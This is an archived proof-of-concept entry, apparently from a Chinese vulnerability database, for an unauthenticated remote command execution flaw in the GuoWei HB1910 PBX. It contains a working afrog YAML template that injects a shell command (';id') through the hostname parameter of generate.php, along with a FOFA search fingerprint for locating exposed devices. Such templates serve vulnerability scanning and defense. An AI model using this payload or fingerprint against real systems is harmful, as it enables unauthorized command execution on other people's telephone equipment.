---
title: 'guowei-hb1910-generate-rce: GuoWei HB1910 PBX generate.php Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: GuoWei HB1910 PBX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/guowei-hb1910-generate-rce.yaml
biupoc_url: https://poc.biu.life/ti/KMyG4b7Q2JC5-oR2NgoWnDPvG-su15WzAUdaRAXCqp6QhFGxfUtebWlkrx556eRC7K44wO-y8S8h_cwcWhMSD8JEkOvaCCjAJvFVgAofV9uzAd8LXlll7fjQhgzNVDExOBI
references:
- https://github.com/zan8in/afrog/issues/160
- https://github.com/Sec-Fork/POC-eeee/blob/main/wpoc/%E6%B7%B1%E5%9C%B3%E5%9B%BD%E5%A8%81%E7%94%B5%E5%AD%90/%E5%9B%BD%E5%A8%81HB1910%E6%95%B0%E5%AD%97%E7%A8%8B%E6%8E%A7%E7%94%B5%E8%AF%9D%E4%BA%A4%E6%8D%A2%E6%9C%BAgenerate.php%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# guowei-hb1910-generate-rce: GuoWei HB1910 PBX generate.php Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KMyG4b7Q2JC5-oR2NgoWnDPvG-su15WzAUdaRAXCqp6QhFGxfUtebWlkrx556eRC7K44wO-y8S8h_cwcWhMSD8JEkOvaCCjAJvFVgAofV9uzAd8LXlll7fjQhgzNVDExOBI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GuoWei HB1910 PBX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GuoWei HB1910 Digital PBX System generate.php interface has an unauthenticated remote command execution vulnerability.An attacker can execute arbitrary system commands by sending a specially crafted request.fofa: body="themes/tenant/images/HB_logo.png"

## PoC

```yaml
id: guowei-hb1910-generate-rce
info:
  name: GuoWei HB1910 PBX generate.php Remote Command Execution
  author: ZacharyZcR
  severity: critical
  verified: false
  description: |-
    GuoWei HB1910 Digital PBX System generate.php interface has an unauthenticated remote command execution vulnerability.
    An attacker can execute arbitrary system commands by sending a specially crafted request.
    fofa: body="themes/tenant/images/HB_logo.png"
  reference:
    - https://github.com/wy876/POC/blob/main/%E6%B7%B1%E5%9C%B3%E5%9B%BD%E5%A8%81%E7%94%B5%E5%AD%90/%E5%9B%BD%E5%A8%81HB1910%E6%95%B0%E5%AD%97%E7%A8%8B%E6%8E%A7%E7%94%B5%E8%AF%9D%E4%BA%A4%E6%8D%A2%E6%9C%BAgenerate.php%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E.md
  tags: guowei,rce
  created: 2024/12/31

rules:
  r0:
    request:
      method: GET
      path: /modules/ping/generate.php?send=Ping&hostname=;id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_guowei-hb1910-generate-rce-guowei-hb1910-pbx-generate-php-remote-command-execution.yaml`](../../pocs/2025/2025_guowei-hb1910-generate-rce-guowei-hb1910-pbx-generate-php-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/guowei-hb1910-generate-rce.yaml
- https://github.com/zan8in/afrog/issues/160
- https://github.com/Sec-Fork/POC-eeee/blob/main/wpoc/%E6%B7%B1%E5%9C%B3%E5%9B%BD%E5%A8%81%E7%94%B5%E5%AD%90/%E5%9B%BD%E5%A8%81HB1910%E6%95%B0%E5%AD%97%E7%A8%8B%E6%8E%A7%E7%94%B5%E8%AF%9D%E4%BA%A4%E6%8D%A2%E6%9C%BAgenerate.php%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
